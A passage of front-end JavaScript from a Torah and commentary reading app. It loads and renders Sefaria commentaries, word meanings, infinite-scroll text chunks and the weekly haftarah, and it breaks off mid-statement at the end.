                    const following = selectionCommentaryState.mode === 'reading'
                        && !selectionCommentaryState.pinned
                        && !selectionCommentaryState.activeCommentaryRef
                        && !selectionInsights?.classList.contains('hidden');
                    if (!following) return;
                    markCommentarySelectedRow(row);
                    void renderReadingCommentary(ref);
                },
            });
            return commentaryPreloader;
        }

        // main.js may finish after the first text renders; try again once the page has loaded.
        window.addEventListener('load', () => ensureCommentaryPreloader()?.refresh(), { once: true });

        function buildGroupedCommentaries(links, currentRef) {
            let commentaryRefs = extractCommentaryRefs(links);
            if (!commentaryRefs.length) {
                const tanakhMatch = CHAPTER_REF_RE.exec(currentRef);
                const tanakhBook = normalizeChapterGridBookName(tanakhMatch?.[1] || '');
                if (tanakhBook && CHAPTER_GRID_BOOKS[tanakhBook]) {
                    const fallbackVerseRef = currentRef.includes(':')
                        ? currentRef
                        : `${tanakhBook} ${tanakhMatch?.[2] || 1}:1`;
                    commentaryRefs = [`Rashi on ${fallbackVerseRef}`];
                }
            }
            return groupCommentaryRefsByAuthor(commentaryRefs);
        }

        async function renderReadingCommentary(ref) {
            if (!selectionInsightsBody || !ref) return;
            const lookupSeq = ++selectionInsightsSeq;
            const isCurrent = () => lookupSeq === selectionInsightsSeq && selectionCommentaryState.mode === 'reading';

            selectionCommentaryState.readingRef = ref;
            selectionCommentaryState.pasukRef = ref;
            selectionCommentaryState.activeCommentaryRef = '';
            selectionCommentaryState.wordInfo = null;
            selectionCommentaryState.selectedText = '';
            selectionInsightsHint.textContent = t('shell.commentary_on') + ` ${readingRefLabel(ref)}`;
            if (!commentaryLinksCache.has(ref)) {
                selectionInsightsBody.setAttribute('aria-busy', 'true');
                selectionInsightsBody.innerHTML = `
                    <div class="rounded-lg border border-slate-200 bg-white px-3 py-3 space-y-2" aria-hidden="true">
                        <div class="sk-reader-para" style="width:45%"></div>
                        <div class="sk-reader-para"></div>
                        <div class="sk-reader-para"></div>
                        <div class="sk-reader-para" style="width:70%"></div>
                    </div>`;
            }

            const { links } = await fetchCommentaryLinksWithFallback([ref]);
            if (!isCurrent()) return;
            const grouped = buildGroupedCommentaries(links, ref);
            selectionCommentaryState.groupedCommentaries = grouped;
            if (!grouped.length) {
                // The steps stay, so the reader can move on to a verse that has some.
                pasukFeed = null;
                pasukFeedShownRef = ref;
                const restoreFocus = captureCommentaryFocus();
                selectionInsightsBody.innerHTML = `<div class="cm-pasuk" data-cm-root>${pasukHeaderHtml()}
                    ${readerAskRowHtml(ref)}
                    <p class="text-xs text-slate-500 italic">${t('shell.no_linked_commentaries_found_for_this')}</p></div>`;
                selectionInsightsBody.setAttribute('aria-busy', 'false');
                wirePasukFeed();
                restoreFocus();
                prefetchAdjacentPesukim();
                return;
            }
            renderSelectionInsightsChooser();
            prefetchAdjacentPesukim();
        }

        async function startReadingCommentary() {
            selectionCommentaryState.mode = 'reading';
            setCommentaryAvailability(true);
            showSelectionInsights();
            selectionCommentaryState.pinned = false;
            const preloader = ensureCommentaryPreloader();
            preloader?.refresh({ immediate: true });
            const ref = preloader?.currentRef() || '';
            if (ref) {
                markCommentarySelectedRow(preloader.currentRow?.() || null);
                await renderReadingCommentary(ref);
            }
            else resetSelectionInsights();
        }

        async function refreshSelectionWordMeaning() {
            const word = String(selectionCommentaryState.wordInfo?.word || '').trim();
            if (!word) return;

            const lang = wordMeaningRequestLang(word);
            try {
                const resp = await fetch(`/api/word/meaning?word=${encodeURIComponent(word)}&lang=${encodeURIComponent(lang)}`);
                if (!resp.ok) return;

                const payload = await resp.json();
                if (!payload?.meaning) return;

                selectionCommentaryState.wordInfo = {
                    word: payload.word || word,
                    meaning: payload.meaning || '',
                    alternatives: Array.isArray(payload.alternatives) ? payload.alternatives : [],
                    ...(payload.meaning_lang ? { meaningLang: payload.meaning_lang } : {}),
                };

                if (selectionCommentaryState.activeCommentaryRef) {
                    await openCommentaryInline(selectionCommentaryState.activeCommentaryRef);
                    return;
                }

                renderSelectionInsightsChooser();
            } catch {
                // Keep existing meaning when lookup refresh fails.
            }
        }

        // One comment of a commentary: its Hebrew paragraph, then its English.
        function renderCommentaryPart(heSource, enSource) {
            const he = normalizeDisplayText(heSource) ? escapeDisplayTextPreservingEmphasis(applyHebrewDisplaySettings(heSource)) : '';
            const en = normalizeDisplayText(enSource) ? escapeDisplayTextPreservingEmphasis(enSource) : '';
            if (!he && !en) return '';

            const hebrewMarkup = he
                ? `<p dir="rtl" lang="he" class="font-hebrew text-start text-[1.05rem] leading-[1.9] text-slate-800">${he.replaceAll('\n', '<br>')}</p>`
                : '';
            const englishGap = he ? ' mt-2' : '';
            const englishMarkup = en
                ? `<p dir="ltr" class="font-serif text-start text-sm leading-relaxed text-slate-700${englishGap}">${en.replaceAll('\n', '<br>')}</p>`
                : '';
            return `<div class="commentary-part">${hebrewMarkup}${englishMarkup}</div>`;
        }

        // A commentary arrives as several comments (Sefaria's passages): they
        // read as one block, in order, with no per-passage heading or number.
        // `passages` is the set of passage numbers the verse links, when the
        // commentary belongs to another verse too; it never empties the block.
        function renderInlineCommentaryLines(data, passages = null) {
            let sourceLines = Array.isArray(data?.lines) ? data.lines : [];
            if (passages?.size) {
                const linked = sourceLines.filter((line) => passages.has(Number(line?.segment)));
                if (linked.length) sourceLines = linked;
            }
            const renderedLines = sourceLines.map((line) => renderCommentaryPart(line?.he || '', line?.en || '')).filter(Boolean);

            if (renderedLines.length) {
                return renderedLines.join('');
            }

            const heFallbackLines = Array.isArray(data?.he) ? data.he : [];
            const enFallbackLines = Array.isArray(data?.en) ? data.en : [];
            const fallbackLen = Math.max(heFallbackLines.length, enFallbackLines.length);

            if (!fallbackLen) {
                return `<p class="text-xs text-slate-500 italic">${t('shell.no_commentary_text_found_for_this')}</p>`;
            }

            return Array.from({ length: fallbackLen }, (_, idx) => renderCommentaryPart(heFallbackLines[idx] || '', enFallbackLines[idx] || ''))
                .filter(Boolean)
                .join('');
        }

        // Content replaced in place, not a view change (audit §2.1 "Swap"):
        // hide, mutate synchronously, fade the new content in. No-op fallback
        // if motion.js hasn't loaded; fadeOpacity itself already goes instant
        // under reduced motion.
        function swapContent(el, mutate) {
            if (!el) { mutate(); return; }
            el.style.opacity = '0';
            mutate();
            const fade = window.ShelahMotion?.fadeOpacity;
            if (fade) void fade(el, 1, { duration: 0.22 });
            else el.style.opacity = '';
        }

        function renderCommentaryView(commentaryRef, data) {
            // One heading: the commentator and the reference, "Rashi on Genesis
            // 1:1", in English and in Sefaria's Hebrew for the same reference.
            const enTitle = String(data?.title || commentaryRef).trim();
            const heTitle = String(data?.heRef || commentaryRefMeta.get(commentaryRef)?.heRef || data?.heTitle || '').trim();
            // The Hebrew half is isolated so its run keeps its own direction
            // inside the English heading.
            const heTitleSuffix = heTitle ? ` · <bdi lang="he">${escapeHtml(heTitle)}</bdi>` : '';
            const displayTitle = isHebrewMode()
                ? escapeHtml(heTitle || enTitle)
                : escapeHtml(enTitle) + heTitleSuffix;

            // Keep the reader's place when the translated payload replaces
            // the plain one in place.
            const previousScroller = selectionInsightsBody.querySelector('[data-commentary-scroll]');
            const previousScrollTop = previousScroller ? previousScroller.scrollTop : 0;

            // M-12: a verse switch fades the new commentary in rather than
            // snapping (audit §3, "Findings: Motion").
            swapContent(selectionInsightsBody, () => {
                selectionInsightsBody.innerHTML = `
                    <div class="rounded-lg border border-slate-200 bg-white px-3 py-3">
                        <div class="flex items-center justify-between gap-2 mb-2">
                            <p class="text-[11px] text-slate-500 font-bold">${t('shell.commentary')}</p>
                            <button type="button" data-onclick="renderSelectionInsightsChooser"
                                class="text-[11px] font-semibold text-[var(--ink-link)] hover:underline">
                                ${t('shell.back_to_list')}
                            </button>
                        </div>
                        <h5 class="text-sm font-semibold text-slate-800 mb-3">${displayTitle}</h5>
                        <div class="max-h-[50dvh] overflow-y-auto pr-1" data-commentary-scroll>
                            ${renderInlineCommentaryLines(data, commentaryLinkedPassages.get(commentaryRef))}
                        </div>
                    </div>
                `;
                if (previousScrollTop) {
                    const scroller = selectionInsightsBody.querySelector('[data-commentary-scroll]');
                    if (scroller) scroller.scrollTop = previousScrollTop;
                }
            });
            selectionInsightsBody.setAttribute('aria-busy', 'false');
            const commentaryHintLabel = localizeCommentaryReferenceLabel(commentaryRef);
            selectionInsightsHint.textContent = t('shell.viewing_commentary') + ` ${commentaryHintLabel}`;
        }

        async function openCommentaryInline(ref) {
            const commentaryRef = String(ref || '').trim();
            if (!commentaryRef || !selectionInsightsBody) return;

            selectionCommentaryState.activeCommentaryRef = commentaryRef;
            // A later click (or "Back to list") supersedes this one; checked
            // after every await so a slow response can't paint over it.
            const isCurrent = () => selectionCommentaryState.activeCommentaryRef === commentaryRef;

            const cached = commentaryTextCache.get(`${commentaryRef}\u0000t`) || commentaryTextCache.get(commentaryRef);
            if (!cached) {
                selectionInsightsHint.textContent = '';
                selectionInsightsBody.setAttribute('aria-busy', 'true');
                selectionInsightsBody.innerHTML = `
                    <div class="rounded-lg border border-slate-200 bg-white px-3 py-3 space-y-2" aria-hidden="true">
                        <div class="sk-reader-para" style="width:60%"></div>
                        <div class="sk-reader-para"></div>
                        <div class="sk-reader-para" style="width:80%"></div>
                        <div class="sk-reader-para"></div>
                    </div>`;
            }

            try {
                // Not preloaded: ask for the translated text alongside the plain
                // one rather than after it, so the translation no longer waits
                // for the plain text to arrive and paint first.
                const translatedRequest = cached ? null : fetchCommentaryText(commentaryRef, { translate: true });
                translatedRequest?.catch(() => { });
                const data = cached || await fetchCommentaryText(commentaryRef);
                if (!isCurrent()) return;
                renderCommentaryView(commentaryRef, data);

                // Progressive translation: only when some lines have Hebrew
                // but no English, and only if the payload we painted isn't
                // already the translated one. (The translated request can have
                // landed in the cache while the plain one was still arriving:
                // that does not mean the plain text on screen is translated.)
                if (data !== commentaryTextCache.get(`${commentaryRef}\u0000t`) && commentaryNeedsTranslation(data)) {
                    try {
                        const translated = await (translatedRequest || fetchCommentaryText(commentaryRef, { translate: true }));
                        if (isCurrent()) renderCommentaryView(commentaryRef, translated);
                    } catch {
                        // The untranslated text is already on screen.
                    }
                }
            } catch {
                if (!isCurrent()) return;
                selectionCommentaryState.activeCommentaryRef = '';
                selectionInsightsBody.innerHTML = `
                    <div class="rounded-lg border border-red-200 bg-red-50 px-3 py-3">
                        <p class="text-sm text-red-700 mb-2">${t('shell.unable_to_load_commentary_text_right')}</p>
                        <button type="button" data-onclick="renderSelectionInsightsChooser"
                            class="text-[11px] font-semibold text-[var(--ink-link)] hover:underline">
                            ${t('shell.back_to_linked_commentaries')}
                        </button>
                    </div>
                `;
                selectionInsightsBody.setAttribute('aria-busy', 'false');
                selectionInsightsHint.textContent = t('shell.could_not_load_commentary');
            }
        }

        async function openRashiCommentaryFromLibrary() {
            let baseRef = String(window.currentTextPayload?.ref || appState.currentView?.value || '').trim();
            if (!baseRef) {
                await readText('Genesis 1', { skipNavigationGrid: true });
                baseRef = 'Genesis 1';
            }

            if (!baseRef.includes(':') && /^(Genesis|Exodus|Leviticus|Numbers|Deuteronomy)\s+\d+$/i.test(baseRef)) {
                baseRef = `${baseRef}:1`;
            }

            const rashiRef = `Rashi on ${baseRef}`;
            setCommentaryAvailability(true);
            showSelectionInsights();

            revealCommentarySidebar();

            await openCommentaryInline(rashiRef);
        }

        function revealCommentarySidebar() {
            if (isMobileViewport()) {
                openMobilePanel('right');
            } else if (appState.prefs.showRightSidebar === false) {
                setSidebarVisibility('right', true);
            }
        }

        // The highlighted text worth a lookup. When there is none the panel is
        // closed, or left as it is, and this answers ''.
        function selectedTextForLookup() {
            if (!selectionInsightsBody || appState.currentView?.type !== 'text') {
                collapseCommentaryPanel();
                return '';
            }

            const selectedText = String(window.getSelection()?.toString() || '').replace(/\s+/g, ' ').trim();
            // A panel the reader opened on purpose (the Commentary button)
            // stays open when they click into the text or select too much.
            const keepReadingPanel = selectionCommentaryState.mode === 'reading';
            if (!selectedText) {
                if (keepReadingPanel) return '';
                // A tap on a verse: its click (handleCommentaryPasukTap) opens
                // the panel a moment after the pointer is released.
                if (Date.now() - lastSegmentPressAt < COMMENTARY_TAP_GRACE_MS) return '';
                resetSelectionInsights();
                collapseCommentaryPanel();
                return '';
            }

            if (selectedText.length > 220) {
                if (!keepReadingPanel) collapseCommentaryPanel();
                return '';
            }

            if (!isCommentaryEligiblePrimaryText()) {
                collapseCommentaryPanel();
                return '';
            }
            return selectedText;
        }

        let lastSegmentPressAt = 0;
        const COMMENTARY_TAP_GRACE_MS = 700;

        // The ref the selection sits in and the refs to try for its commentary,
        // most specific first (verse, passage, chapter, daf).
        function commentaryRefCandidatesForSelection(sel) {
            const range = sel.rangeCount > 0 ? sel.getRangeAt(0) : null;
            const container = range?.commonAncestorContainer;
            const anchor = container?.nodeType === Node.ELEMENT_NODE ? container : (container?.parentElement ?? null);
            const segmentRow = anchor?.closest?.('.segment-row') || null;

            // The chunk the highlighted verse sits in, not just the first one
            // loaded: with infinite scroll the reader may be in a later chapter.
            const currentRef = (segmentRow && commentaryBaseRefForRow(segmentRow))
                || String(window.currentTextPayload?.ref || appState.currentView?.value || '').trim();
            const segmentRef = buildSegmentReference(currentRef, segmentRow?.dataset?.segment || '');
            const candidates = [];

            if (segmentRef) {
                candidates.push(segmentRef);
            }
            if (currentRef) {
                candidates.push(currentRef);
            }
            if (currentRef.includes(':')) {
                candidates.push(currentRef.split(':')[0]);
            }

            const talmudDafBaseMatch = /^(\S+(?:\s+\S+)*?\s+\d+[ab])(?::\d+)?$/i.exec(currentRef);
            if (talmudDafBaseMatch?.[1]) {
                candidates.push(String(talmudDafBaseMatch[1]).trim());
            }
            return { currentRef, candidates, segmentRow };
        }

        // Skeleton feedback as soon as we know this lookup won't resolve
        // instantly from cache. This used to only paint when the panel
        // was already open, so a first selection (panel closed) showed
        // nothing at all until the network round-trip finished -- which
        // read as the sidebar hanging rather than loading. Opening the
        // panel early means a selection that ends up with no commentary
        // or meaning briefly flashes open then collapses (see the
        // `collapseCommentaryPanel()` call below); that's preferable to
        // no feedback during a slow lookup.
        function showSelectionLoadingSkeleton() {
            selectionCommentaryState.activeCommentaryRef = '';
            selectionInsightsBody.setAttribute('aria-busy', 'true');
            selectionInsightsBody.innerHTML = `
                <div class="rounded-lg border border-slate-200 bg-white px-3 py-3 space-y-2" aria-hidden="true">
                    <div class="sk-reader-para" style="width:45%"></div>
                    <div class="sk-reader-para"></div>
                    <div class="sk-reader-para"></div>
                    <div class="sk-reader-para" style="width:70%"></div>
                </div>`;
            showSelectionInsights();
            revealCommentarySidebar();
        }

        // The word a one-word selection names, stripped of punctuation ('' for
        // a longer selection, which is a passage, not a word to look up).
        function singleWordOf(selectedText) {
            if (selectedText.split(/\s+/).length !== 1) return '';
            return selectedText.replace(/[^A-Za-z\u0590-\u05FF'-]/g, '').trim();
        }

        // The UI language to ask /api/word/meaning for. A Hebrew word in Hebrew
        // mode stays on the English lexicon gloss, as the server also decides.
        function wordMeaningRequestLang(word) {
            const lang = isHebrewMode() ? 'he' : getCurrentLanguage();
            return lang === 'he' && containsHebrewLetters(word) ? 'en' : lang;
        }

        function fetchWordMeaning(cleanWord) {
            if (!cleanWord) return Promise.resolve(null);
            const lang = wordMeaningRequestLang(cleanWord);
            return fetch(`/api/word/meaning?word=${encodeURIComponent(cleanWord)}&lang=${encodeURIComponent(lang)}`)
                .then(async (resp) => {
                    // A word with no lexicon entry is a result, not a failure:
                    // the panel says so instead of staying silent.
                    if (resp.status === 404) return { word: cleanWord, meaning: '', alternatives: [], notFound: true };
                    if (!resp.ok) return null;
                    return await resp.json();
                })
                .catch(() => null);
        }

        function normalizeWordInfo(info, cleanWord) {
            return {
                word: info.word || cleanWord,
                meaning: info.meaning || '',
                alternatives: Array.isArray(info.alternatives) ? info.alternatives : [],
                ...((info.meaning_lang || info.meaningLang) ? { meaningLang: info.meaning_lang || info.meaningLang } : {}),
                notFound: Boolean(info.notFound) && !info.meaning,
            };
        }

        function mergeLateWordMeaning(wordPromise, cleanWord, isCurrent) {
            void wordPromise.then((lateWordInfo) => {
                if (!isCurrent() || !(lateWordInfo?.meaning || lateWordInfo?.notFound)) return;
                selectionCommentaryState.wordInfo = normalizeWordInfo(lateWordInfo, cleanWord);
                // Only re-render the list view; an open commentary keeps
                // the meaning for when the reader goes back to the list.
                if (!selectionCommentaryState.activeCommentaryRef) renderSelectionInsightsChooser();
            });
        }

        // The word meaning if it has already arrived. If not, and there are
        // commentaries to show, it is left pending (merged in when it lands);
        // with nothing else to show, it is waited for.
        async function settledWordInfo(wordPromise, hasCommentaries) {
            const WORD_PENDING = Symbol('word-pending');
            const wordInfo = await Promise.race([wordPromise, Promise.resolve(WORD_PENDING)]);
            if (wordInfo !== WORD_PENDING) return { wordInfo, pending: false };
            if (hasCommentaries) return { wordInfo: null, pending: true };
            return { wordInfo: await wordPromise, pending: false };
        }

        async function updateSelectionInsights() {
            // Newer selections (or a cleared one) supersede older lookups:
            // every await below is followed by an isCurrent() check so a slow
            // response can't paint over the passage the reader has moved to.
            const lookupSeq = ++selectionInsightsSeq;
            const isCurrent = () => lookupSeq === selectionInsightsSeq;

            const selectedText = selectedTextForLookup();
            if (!selectedText) return;

            const { currentRef, candidates, segmentRow } = commentaryRefCandidatesForSelection(window.getSelection());
            selectionCommentaryState.mode = 'selection';
            selectionCommentaryState.readingRef = '';
            selectionCommentaryState.pinned = false;
            markCommentarySelectedRow(segmentRow);

            const cleanWord = singleWordOf(selectedText);

            selectionInsightsHint.textContent = t('shell.loading_commentary');
            if (selectionInsightsBody && !commentaryLinksCache.has(candidates[0])) showSelectionLoadingSkeleton();

            const commentaryPromise = fetchCommentaryLinksWithFallback(candidates);
            const wordPromise = fetchWordMeaning(cleanWord);

            // Don't hold the commentary list hostage to the word lookup (it can
            // fall back to an online translation): if the links arrive first,
            // render them now and merge the meaning in when it lands.
            const { links, resolvedRef } = await commentaryPromise;
            if (!isCurrent()) return;
            selectionCommentaryState.pasukRef = resolvedRef || '';
            const groupedCommentaries = buildGroupedCommentaries(links, currentRef);
            const { wordInfo, pending } = await settledWordInfo(wordPromise, groupedCommentaries.length > 0);
            if (!isCurrent()) return;

            const hasWordMeaning = Boolean(cleanWord && wordInfo?.meaning);
            if (!groupedCommentaries.length && !hasWordMeaning) {
                collapseCommentaryPanel();
                return;
            }

            if (pending) mergeLateWordMeaning(wordPromise, cleanWord, isCurrent);

            selectionCommentaryState.groupedCommentaries = groupedCommentaries;
            const wordNotFound = Boolean(cleanWord && wordInfo?.notFound);
            selectionCommentaryState.wordInfo = hasWordMeaning || wordNotFound ? normalizeWordInfo(wordInfo, cleanWord) : null;
            selectionCommentaryState.selectedText = selectedText;
            setCommentaryAvailability(true);

            renderSelectionInsightsChooser();
            showSelectionInsights();
            revealCommentarySidebar();
        }

        let selectionInsightsSeq = 0;
        let selectionInsightsTimer = null;

        // Head start for the links lookup: a text selection begins with a
        // pointerdown on the verse, ~150ms+ before mouseup and the debounced
        // updateSelectionInsights() run, so start the segment-level request
        // then. One request per verse (cached + de-duplicated in
        // fetchCommentaryLinks), primary text only.
        function prefetchSegmentCommentaryLinks(event) {
            if (appState.currentView?.type !== 'text' || !isCommentaryEligiblePrimaryText()) return;
            const segmentRow = /** @type {Element} */ (event.target)?.closest?.('.segment-row');
            if (!segmentRow?.dataset?.segment) return;
            lastSegmentPressAt = Date.now();
            // The verse the reader pressed on is the verse they are on: the
            // preloader loads its commentary and text (and, if the panel is
            // following the reading, lists it).
            const preloader = ensureCommentaryPreloader();
            if (preloader) {
                preloader.focusRow(segmentRow);
                return;
            }
            const normalized = commentaryRefForRow(segmentRow);
            if (normalized) fetchCommentaryLinks(normalized);
        }

        function scheduleSelectionInsightsUpdate() {
            if (selectionInsightsTimer) {
                clearTimeout(selectionInsightsTimer);
            }
            selectionInsightsTimer = setTimeout(() => {
                void updateSelectionInsights();
            }, 120);
        }

        function bindSelectionInsightsEvents() {
            const targets = [
                document.getElementById('readerSources'),
                document.getElementById('readerContent'),
            ];

            targets.forEach((target) => {
                if (!target || target.dataset.selectionBound === '1') return;
                target.dataset.selectionBound = '1';
                target.addEventListener('pointerdown', prefetchSegmentCommentaryLinks, { passive: true });
                target.addEventListener('click', handleCommentaryPasukTap);
                target.addEventListener('mouseup', scheduleSelectionInsightsUpdate);
                target.addEventListener('touchend', scheduleSelectionInsightsUpdate);
                target.addEventListener('keyup', scheduleSelectionInsightsUpdate);
            });
        }

        function getRefTrackingKey(refValue) {
            const normalized = normalizeLibraryLookupKey(refValue);
            if (normalized) return normalized;
            return String(refValue || '').toLowerCase().trim();
        }

        function getCurrentTextPayloadChain() {
            if (Array.isArray(window.currentTextPayloadChain) && window.currentTextPayloadChain.length) {
                return window.currentTextPayloadChain.filter(Boolean);
            }
            return window.currentTextPayload ? [window.currentTextPayload] : [];
        }

        function normalizeAdjacentRef(refValue) {
            return String(refValue || '')
                .replace(/\s+/g, ' ')
                .trim()
                .replace(/:\d+(?:-\d+)?$/i, '')
                .toLowerCase();
        }

        async function ensurePayloadAdjacentRefs(payload) {
            if (!payload || typeof payload !== 'object') return payload;
            if (payload.prev && payload.next) return payload;

            const currentRef = String(payload.ref || '').trim();
            if (!currentRef) return payload;

            const indexTitle = String(payload.title || '').trim() || currentRef.replace(/^(\S+(?:\s+\S+)*?)\s+\S+$/, '$1').trim();
            if (!indexTitle) return payload;

            const refs = await fetchIndexLeafRefs(indexTitle);
            if (!Array.isArray(refs) || refs.length < 2) return payload;

            const compactRefs = [];
            const seen = new Set();
            refs.forEach((ref) => {
                const normalized = normalizeAdjacentRef(ref);
                if (!normalized || seen.has(normalized)) return;
                seen.add(normalized);
                compactRefs.push(String(ref).replace(/\s+/g, ' ').trim().replace(/:\d+(?:-\d+)?$/i, ''));
            });
            if (compactRefs.length < 2) return payload;

            const currentNormalized = normalizeAdjacentRef(currentRef);
            const idx = compactRefs.findIndex((ref) => normalizeAdjacentRef(ref) === currentNormalized);
            if (idx < 0) return payload;

            if (!payload.prev && idx > 0) {
                payload.prev = compactRefs[idx - 1];
            }
            if (!payload.next && idx < compactRefs.length - 1) {
                payload.next = compactRefs[idx + 1];
            }

            return payload;
        }

        function resetInfiniteReaderState(seedPayload = null) {
            infiniteReaderState.generation += 1;
            infiniteReaderState.loading = false;
            infiniteReaderState.loadingPrev = false;
            infiniteReaderState.nextRef = String(seedPayload?.next || '').trim();
            infiniteReaderState.prevRef = String(seedPayload?.prev || '').trim();
            infiniteReaderState.haftarah = null;
            infiniteReaderState.seenRefs = new Set();
            infiniteReaderState.currentVisibleChunkIndex = 0;

            if (infiniteReaderState.sectionObserver) {
                infiniteReaderState.sectionObserver.disconnect();
                infiniteReaderState.sectionObserver = null;
            }

            let seedChain = [];
            if (Array.isArray(window.currentTextPayloadChain)) seedChain = window.currentTextPayloadChain;
            else if (seedPayload) seedChain = [seedPayload];

            seedChain.forEach((chunk) => {
                const refKey = getRefTrackingKey(chunk?.ref || chunk?.title || '');
                if (refKey) infiniteReaderState.seenRefs.add(refKey);
            });

            // Clear prevRef if it is already loaded in the chain
            if (infiniteReaderState.prevRef) {
                const prevKey = getRefTrackingKey(infiniteReaderState.prevRef);
                if (prevKey && infiniteReaderState.seenRefs.has(prevKey)) {
                    infiniteReaderState.prevRef = '';
                }
            }
        }

        function shouldLoadNextTextChunk(thresholdPx = 420) {
            if (appState.currentView?.type !== 'text') return false;
            if (infiniteReaderState.loading) return false;

            const nextRef = String(infiniteReaderState.nextRef || '').trim();
            if (!nextRef) return false;

            const nextRefKey = getRefTrackingKey(nextRef);
            if (nextRefKey && infiniteReaderState.seenRefs.has(nextRefKey)) {
                return false;
            }

            const target = getPrimaryScrollElement();
            const isPageTarget = target === document.documentElement || target === document.body;
            const distanceFromBottom = isPageTarget
                ? Math.max(0, (document.documentElement.scrollHeight || 0) - ((window.pageYOffset || 0) + window.innerHeight))
                : Math.max(0, target.scrollHeight - (target.scrollTop + target.clientHeight));

            return distanceFromBottom <= thresholdPx;
        }

        // ─── Haftarah after the weekly parasha ──────────────────────────────────
        // The week's parasha and its haftarah for the reader's community. One
        // cache slot per community (the haftarah differs between them in some
        // weeks); a request already in flight is shared.
        function readerCommunity() {
            return window.ShelahState?.getMinhag?.() || 'sephardi';
        }

        function freshWeeklyParasha() {
            const cached = textsCache.parashaQuickLink;
            return cached && cached.minhag === readerCommunity()
                && (Date.now() - textsCache.parashaQuickLinkTs) < PARASHA_CACHE_TTL_MS
                ? cached
                : null;
        }

        function fetchWeeklyParasha() {
            const fresh = freshWeeklyParasha();
            if (fresh) return Promise.resolve(fresh);
            const minhag = readerCommunity();
            if (textsCache.parashaRequest?.minhag === minhag) return textsCache.parashaRequest.promise;

            const promise = (async () => {
                const resp = await regionFetch(`/api/parasha?minhag=${encodeURIComponent(minhag)}`);
                if (!resp.ok) throw new Error(`parasha ${resp.status}`);

                const data = await resp.json();
                const enTitle = (data.title || 'Parashat HaShavua').trim();
                // The Sefaria-calendars source (data.source === 'sefaria-calendars')
                // always includes a Hebrew title; the Hebcal-converter fallback
                // (data.source === 'calendar-fallback', used when Sefaria is down)
                // only returns the bare English parasha name. Derive the Hebrew
                // name ourselves in that case rather than showing English text
                // under a Hebrew-mode heading.
                const heTitle = (data.heTitle || '').trim() || holidayNameToHebrew(enTitle);
                const haftarahRef = String(data.haftarah?.ref || '').trim();
                const payload = {
                    ref: data.ref || 'Genesis 1',
                    enTitle,
                    heTitle,
                    minhag,
                    daily: Array.isArray(data.daily) ? data.daily : [],
                    haftarah: haftarahRef ? { ref: haftarahRef, heTitle: String(data.haftarah.heTitle || '').trim() } : null,
                };
                payload.titleEn = payload.heTitle
                    ? `${payload.enTitle} · ${payload.heTitle}`
                    : payload.enTitle;
                payload.titleHe = payload.heTitle || payload.enTitle;

                textsCache.parashaQuickLink = payload;
                textsCache.parashaQuickLinkTs = Date.now();
                return payload;
            })().finally(() => {
                if (textsCache.parashaRequest?.promise === promise) textsCache.parashaRequest = null;
            });
            textsCache.parashaRequest = { minhag, promise };
            return promise;
        }

        // The week's haftarah when `chunk` is the week's parasha, else null.
        function weeklyHaftarahFor(chunk, weekly) {
            if (!weekly?.haftarah?.ref) return null;
            const parashaKey = getRefTrackingKey(weekly.ref);
            return parashaKey && getRefTrackingKey(chunk?.ref) === parashaKey ? weekly.haftarah : null;
        }

        // The parasha's own `next` runs on into the following chapter of the
        // Torah; the week's reading ends with its haftarah, so that comes next.
        function followWithHaftarah(haftarah) {
            infiniteReaderState.haftarah = haftarah;
            infiniteReaderState.nextRef = haftarah.ref;
        }

        function haftarahIsNext() {
            const haftarah = infiniteReaderState.haftarah;
            return Boolean(haftarah && infiniteReaderState.nextRef
                && getRefTrackingKey(infiniteReaderState.nextRef) === getRefTrackingKey(haftarah.ref));
        }

        // Only the parasha the reader just opened, and only while nothing has
        // been appended after it yet.
        async function followWeeklyParashaWithHaftarah(data) {
            try {
                const haftarah = weeklyHaftarahFor(data, await fetchWeeklyParasha());
                const chain = getCurrentTextPayloadChain();
                if (!haftarah || window.currentTextPayload !== data || chain[chain.length - 1] !== data) return;
                followWithHaftarah(haftarah);
                const status = document.getElementById('infiniteReaderStatus');
                if (status) status.outerHTML = infiniteReaderStatusMarkup();
                if (shouldLoadNextTextChunk(260)) void loadNextTextChunk();
            } catch {
                // No haftarah to show: the reader ends where it always did.
            }
        }

        // "Haftarah — Isaiah 40:27-41:16": the reference in the reader's own
        // language, set apart (bdi) so its punctuation keeps its order in a
        // right-to-left line.
        function haftarahHeadingMarkup(ref, heTitle) {
            const label = isHebrewMode()
                ? (String(heTitle || '').trim() || localizeReferenceLabel(ref))
                : localizeReferenceLabel(ref);
            return `${escapeHtml(t('shell.haftarah'))} — <bdi>${escapeHtml(label)}</bdi>`;
        }

        function infiniteReaderStatusMarkup() {
            if (appState.currentView?.type !== 'text') return '';
            if (infiniteReaderState.loading) {
                const heading = haftarahIsNext()
                    ? `<h2 class="reader-haftarah-heading">${haftarahHeadingMarkup(infiniteReaderState.haftarah.ref, infiniteReaderState.haftarah.heTitle)}</h2>`
                    : '';
                return `<div id="infiniteReaderStatus" role="status" aria-live="polite" class="${heading ? 'reader-haftarah-pending' : 'mt-3'} space-y-2">
                    ${heading}
                    <div class="sk-reader-para" aria-hidden="true"></div>
                    <div class="sk-reader-para" aria-hidden="true" style="width:80%"></div>
                </div>`;
            }
            if (infiniteReaderState.nextRef) {
                const label = haftarahIsNext()
                    ? haftarahHeadingMarkup(infiniteReaderState.haftarah.ref, infiniteReaderState.haftarah.heTitle)
                    : escapeHtml(localizeCommentaryReferenceLabel(infiniteReaderState.nextRef));
                return `<div id="infiniteReaderStatus" class="mt-3 text-center font-serif text-sm text-slate-600"><span class="underline underline-offset-4 decoration-slate-300">${label}</span></div>`;
            }
            return `<div id="infiniteReaderStatus" class="mt-3 text-xs text-slate-400 italic">${t('shell.end_of_available_sections')}</div>`;
        }

        async function loadNextTextChunk() {
            if (!shouldLoadNextTextChunk()) return;

            const requestedNextRef = String(infiniteReaderState.nextRef || '').trim();
            if (!requestedNextRef) return;

            const loadingHaftarah = haftarahIsNext();
            // Read before the await: a new text resets the state while this fetch runs.
            const haftarahHeTitle = infiniteReaderState.haftarah?.heTitle || '';
            infiniteReaderState.loading = true;
            renderCurrentTextByLayout({ preserveScroll: false });

            try {
                const { payload: fetched, resolvedRef } = await fetchTextPayloadWithFallback(requestedNextRef);
                if (!fetched || fetched.error) {
                    logReliability('text-next-load-error', {
                        requested: requestedNextRef,
                        error: fetched?.error || 'unknown',
                    });
                    infiniteReaderState.nextRef = '';
                    return;
                }

                // The haftarah is a reading of its own: the chapters around it in
                // the Prophets are not what follows or precedes it here. A copy,
                // so the cached payload stays a plain text.
                const nextData = loadingHaftarah
